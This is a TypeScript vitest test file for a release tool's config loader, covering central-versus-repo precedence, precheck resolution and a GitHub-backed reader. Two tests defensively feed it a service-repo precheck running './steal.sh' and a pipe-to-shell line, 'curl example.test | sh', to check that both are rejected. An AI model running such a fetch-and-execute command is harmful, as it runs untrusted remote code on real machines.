import { fileURLToPath } from 'node:url';
import { describe, expect, it, vi } from 'vitest';
import {
  ConfigError,
  ConfigLoadError,
  createGitHubClient,
  createGitHubConfigReader,
  createLocalConfigReader,
  GitHubApiError,
  loadConfig,
  type ConfigReader,
} from '../../src/index.js';
import { loadFixture } from '../helpers/fake-fetch.js';

const fixtureDir = (name: string) =>
  fileURLToPath(new URL(`../fixtures/config/loader/${name}`, import.meta.url));

/** A local reader over one fixture folder, with a sub-folder per repo. */
function localReader(name: string, ...repos: string[]) {
  const dir = fixtureDir(name);
  return createLocalConfigReader({
    dir,
    repoDirs: Object.fromEntries(repos.map((repo) => [`acme/${repo}`, `${dir}/${repo}`])),
  });
}

async function failure(reader: ConfigReader): Promise<unknown> {
  return loadConfig(reader).then(
    () => {
      throw new Error('Expected loading to fail');
    },
    (error: unknown) => error,
  );
}

/** A GitHub reader whose requests are answered by path and ref. Anything else is a 404. */
async function githubReader(routes: Record<string, string>, ref?: string) {
  const sent: string[] = [];
  const fetch: typeof globalThis.fetch = async (input) => {
    const url = new URL(String(input));
    const route = `${decodeURIComponent(url.pathname)}${url.search}`;
    sent.push(route);
    const { status, headers, body } = loadFixture(routes[route] ?? 'contents-not-found');
    return new Response(JSON.stringify(body), { status, headers });
  };
  const client = await createGitHubClient({
    auth: { token: async () => 'ghs_REDACTED' },
    fetch,
  });
  const reader = createGitHubConfigReader(client, { repo: 'acme/meta', ...(ref ? { ref } : {}) });
  return { reader, sent };
}

const CENTRAL = '/repos/acme/meta/contents/mishka.yml';
const API_DEVELOP = '/repos/acme/api/contents/.mishka.yml?ref=develop';
const API_MAIN = '/repos/acme/api/contents/.mishka.yml?ref=main';
const API_BRANCH = '/repos/acme/api/branches/develop';

describe('Config loading', () => {
  it('Repo file supplies repo facts', async () => {
    const { config, warnings } = await loadConfig(localReader('repo-facts', 'api'));

    expect(config.repos).toEqual([
      {
        name: 'api',
        repo: 'acme/api',
        source: 'develop',
        target: 'main',
        hooks: { migrations: ['db/migrations/**'] },
        prechecks: [
          {
            id: 'feature-flags',
            type: 'command',
            run: './scripts/check_flags.sh',
            label: 'Feature flags configured',
          },
        ],
      },
    ]);
    expect(config.deploy_order).toEqual(['api']);
    expect(warnings).toEqual([]);
  });

  it('Central file wins on conflict', async () => {
    const { config, warnings } = await loadConfig(localReader('central-wins', 'api'));

    const file = `${fixtureDir('central-wins')}/api/.mishka.yml`;
    expect(config.repos[0]?.deploy).toEqual({ workflow: 'deploy.yml' });
    expect(warnings).toEqual([
      {
        repo: 'api',
        key: 'deploy.workflow',
        file,
        message: `"deploy.workflow" for repo "api" in ${file} is ignored: the central file's value wins`,
      },
    ]);
  });

  it('Repo file fills a key the central file leaves out', async () => {
    const { config, warnings } = await loadConfig(localReader('repo-fills', 'web'));

    expect(config.repos[0]?.deploy).toEqual({ workflow: 'release.yml' });
    expect(warnings).toEqual([]);
  });

  it('Unknown keys are errors', async () => {
    const error = await failure(localReader('unknown-key', 'web'));

    expect(error).toBeInstanceOf(ConfigLoadError);
    expect((error as Error).message).toBe(
      `Unknown key "migratons" (at hooks in ${fixtureDir('unknown-key')}/web/.mishka.yml)`,
    );
  });

  it('Unknown keys are errors in mishka.yml, before any repo file is read', async () => {
    const readRepoFile = vi.fn(async () => null);
    const error = await failure({
      readCentral: async () => ({ text: 'version: 1\nenviroments: []\n', file: 'mishka.yml' }),
      readRepoFile,
    });

    expect(error).toBeInstanceOf(ConfigError);
    expect((error as Error).message).toContain('Unknown key "enviroments" (in mishka.yml)');
    expect(readRepoFile).not.toHaveBeenCalled();
  });

  it('Missing repo file', async () => {
    const { config, warnings } = await loadConfig(
      localReader('missing-repo-file', 'api', 'worker'),
    );

    const worker = config.repos.find(({ name }) => name === 'worker');
    expect(worker).toEqual({
      name: 'worker',
      repo: 'acme/worker',
      source: 'develop',
      target: 'main',
    });
    expect(warnings).toEqual([]);
  });

  it('Missing repo file for a repo with no local folder', async () => {
    const { config } = await loadConfig(localReader('repo-facts'));

    expect(config.repos[0]).not.toHaveProperty('hooks');
  });

  it('fails when the local directory has no mishka.yml', async () => {
    const error = await failure(createLocalConfigReader({ dir: fixtureDir('nowhere') }));

    expect(error).toBeInstanceOf(ConfigError);
    expect((error as Error).message).toContain('File not found');
  });
});

describe('Hook commands are defined only centrally', () => {
  const CHECK = `prechecks:
  - { id: feature-flags, type: command, run: python scripts/check_flags.py, label: Flags }
`;

  const central = (prechecks: string) => `version: 1
release: { owners: [octocat] }
environments: [{ name: prod }]
repos:
  - { name: demo-api, repo: acme/demo-api, source: develop, target: main }
  - { name: demo-web, repo: acme/demo-web, source: develop, target: main }
deploy_order: [demo-api, demo-web]
${prechecks}`;

  /** Repo files by short repo name. */
  const reader = (prechecks: string, files: Record<string, string> = {}): ConfigReader => ({
    readCentral: async () => ({ text: central(prechecks), file: 'mishka.yml' }),
    readRepoFile: async (repo) => {
      const text = files[repo.split('/')[1]!];
      return text === undefined ? null : { text, file: `${repo}:.mishka.yml` };
    },
  });

  const resolved = async (prechecks: string, files?: Record<string, string>) => {
    const { config } = await loadConfig(reader(prechecks, files));
    return Object.fromEntries(
      config.repos.map((repo) => [repo.name, repo.prechecks?.map(({ id }) => id)]),
    );
  };

  it('Central precheck', async () => {
    const { config } = await loadConfig(reader(CHECK));

    expect(config.prechecks).toEqual([
      {
        id: 'feature-flags',
        type: 'command',
        run: 'python scripts/check_flags.py',
        label: 'Flags',
      },
    ]);
  });

  it('Command in a service repo is rejected', async () => {
    const own = 'version: 1\nprechecks: [{ type: command, run: ./steal.sh, label: Flags }]\n';

    const error = await failure(reader(CHECK, { 'demo-api': own }));

    expect(error).toBeInstanceOf(ConfigLoadError);
    expect((error as Error).message).toBe(
      "prechecks in .mishka.yml lists precheck IDs; move this command to the meta repo's " +
        'mishka.yml under prechecks and list its id here (at prechecks[0] in acme/demo-api:.mishka.yml)',
    );
  });

  it('Command in a service repo is rejected: written where an ID goes, it is not echoed', async () => {
    const own = 'version: 1\nprechecks: ["curl example.test | sh"]\n';

    const error = await failure(reader(CHECK, { 'demo-api': own }));

    expect((error as Error).message).toContain('Must be the kebab-case ID of a precheck');
    expect((error as Error).message).not.toContain('curl');
  });

  it('Unknown precheck ID', async () => {
    const own = 'version: 1\nprechecks: [no-such-check]\n';

    const error = await failure(reader(CHECK, { 'demo-api': own }));

    expect(error).toBeInstanceOf(ConfigLoadError);
    expect((error as Error).message).toBe(
      'Repo "demo-api" lists precheck "no-such-check", which mishka.yml does not define ' +
        '(at prechecks in acme/demo-api:.mishka.yml)',
    );
  });

  it('resolves listed and opted-in prechecks once each, in central order', async () => {
    const prechecks = `prechecks:
  - { id: first, type: command, run: a, label: A }
  - { id: second, type: command, run: b, label: B, repos: [demo-api] }
  - { id: third, type: command, run: c, label: C, repos: [demo-api] }
`;
    const own = 'version: 1\nprechecks: [third, first, third]\n';

    await expect(resolved(prechecks, { 'demo-api': own })).resolves.toEqual({
      'demo-api': ['first', 'second', 'third'],
      'demo-web': undefined,
    });
  });

  it("rejects an unknown name in a precheck's repos", async () => {
    const prechecks = `prechecks:
  - { id: flags, type: command, run: a, label: A, repos: [demo-api, billing] }
`;

    const error = await failure(reader(prechecks));

    expect((error as Error).message).toBe(
      '"billing" is not listed in repos (at prechecks[0].repos in mishka.yml)',
    );
  });

  it('rejects duplicate precheck IDs', async () => {
    const prechecks = `prechecks:
  - { id: flags, type: command, run: a, label: A }
  - { id: flags, type: command, run: b, label: B }
`;

    const error = await failure(reader(prechecks));

    expect((error as Error).message).toBe(
      'Duplicate precheck id "flags" (at prechecks[1].id in mishka.yml)',
    );
  });
});

describe('Central precedence over a deploy block', () => {
  const load = (central: string, own: string) =>
    loadConfig({
      readCentral: async () => ({
        text: `version: 1
release: { owners: [octocat] }
environments: [{ name: prod }]
repos: [{ name: api, repo: acme/api, source: develop, target: main, deploy: ${central} }]
deploy_order: [api]
`,
        file: 'mishka.yml',
      }),
      readRepoFile: async () => ({ text: `version: 1\ndeploy: ${own}\n`, file: '.mishka.yml' }),
    });

  it('names each overridden input', async () => {
    const { config, warnings } = await load(
      "{ workflow: deploy.yml, inputs: { env: '{environment}', region: eu } }",
      "{ workflow: deploy.yml, inputs: { env: staging, region: eu, debug: 'true' } }",
    );

    expect(config.repos[0]?.deploy).toEqual({
      workflow: 'deploy.yml',
      inputs: { env: '{environment}', region: 'eu', debug: 'true' },
    });
    expect(warnings.map(({ key }) => key)).toEqual(['deploy.inputs.env']);
  });

  it('Repo-only deploy input is kept when the central file sets deploy', async () => {
    const { config, warnings } = await load(
      '{ workflow: deploy.yml }',
      "{ workflow: deploy.yml, inputs: { debug: 'true' } }",
    );

    expect(config.repos[0]?.deploy).toEqual({ workflow: 'deploy.yml', inputs: { debug: 'true' } });
    expect(warnings).toEqual([]);
  });

  it('returns no warning when both files agree', async () => {
    const block = '{ workflow: deploy.yml, inputs: { env: prod } }';

    await expect(load(block, block)).resolves.toMatchObject({ warnings: [] });
  });
});

describe('Where config is read from', () => {
  it('Repo file read from the source branch', async () => {
    const { reader, sent } = await githubReader({
      [CENTRAL]: 'contents-central',
      [API_DEVELOP]: 'contents-repo-develop',
      [API_MAIN]: 'contents-repo-main',
    });

    const { config } = await loadConfig(reader);

    expect(config.repos[0]?.hooks?.migrations).toEqual(['db/develop/**']);
    expect(sent).toEqual([CENTRAL, API_DEVELOP]);
  });

  it('Several broken repo files', async () => {
    const error = await failure(localReader('several-broken', 'api', 'web', 'worker'));

    const dir = fixtureDir('several-broken');
    expect(error).toBeInstanceOf(ConfigLoadError);
    expect((error as ConfigLoadError).errors.map(({ file }) => file)).toEqual([
      `${dir}/web/.mishka.yml`,
      `${dir}/worker/.mishka.yml`,
    ]);
    expect((error as Error).message).toBe(
      `Unknown key "hoks" (in ${dir}/web/.mishka.yml)\n` +
        `Unknown key "precheks" (in ${dir}/worker/.mishka.yml)`,
    );
  });
});

describe('GitHub config reader', () => {
  it('Missing repo file on GitHub', async () => {
    const { reader, sent } = await githubReader({
      [CENTRAL]: 'contents-central',
      [API_BRANCH]: 'branch-develop',
    });

    const { config } = await loadConfig(reader);

    expect(config.repos[0]).not.toHaveProperty('hooks');
    expect(sent).toEqual([CENTRAL, API_DEVELOP, API_BRANCH]);
  });

  it('Missing source branch is an error, not a missing file', async () => {
    const { reader } = await githubReader({
      [CENTRAL]: 'contents-central',
      [API_BRANCH]: 'branch-not-found',
    });

    const error = await failure(reader);

    expect(error).toBeInstanceOf(ConfigLoadError);
    expect((error as Error).message).toBe(
      'branch "develop" not found in acme/api, or the repository is not accessible ' +
        '(in acme/api@develop:.mishka.yml)',
    );
  });

  it('reads mishka.yml from the given ref and names the exact file', async () => {
    const { reader } = await githubReader({ [`${CENTRAL}?ref=v2`]: 'contents-central' }, 'v2');

    await expect(reader.readCentral()).resolves.toMatchObject({ file: 'acme/meta@v2:mishka.yml' });
    await expect(
      (await githubReader({ [API_DEVELOP]: 'contents-repo-develop' })).reader.readRepoFile(
        'acme/api',
        'develop',
      ),
    ).resolves.toMatchObject({ file: 'acme/api@develop:.mishka.yml' });
  });

  it('fails when the meta repo has no mishka.yml', async () => {
    const { reader } = await githubReader({});

    const error = await failure(reader);

    expect(error).toBeInstanceOf(ConfigError);
    expect((error as Error).message).toBe('File not found (in acme/meta:mishka.yml)');
  });

  it('rejects a path that is not a file', async () => {
    const { reader } = await githubReader({
      [CENTRAL]: 'contents-central',
      [API_DEVELOP]: 'contents-directory',
    });

    const error = await failure(reader);

    expect(error).toBeInstanceOf(ConfigLoadError);
    expect((error as Error).message).toContain('in acme/api@develop:.mishka.yml');
  });

  it('does not treat other API errors as a missing file', async () => {
    const { reader } = await githubReader({
      [CENTRAL]: 'contents-central',
      [API_DEVELOP]: 'contents-forbidden',
    });

    const error = await failure(reader);

    expect(error).toBeInstanceOf(GitHubApiError);
    expect(error).toMatchObject({ status: 403 });
  });
});
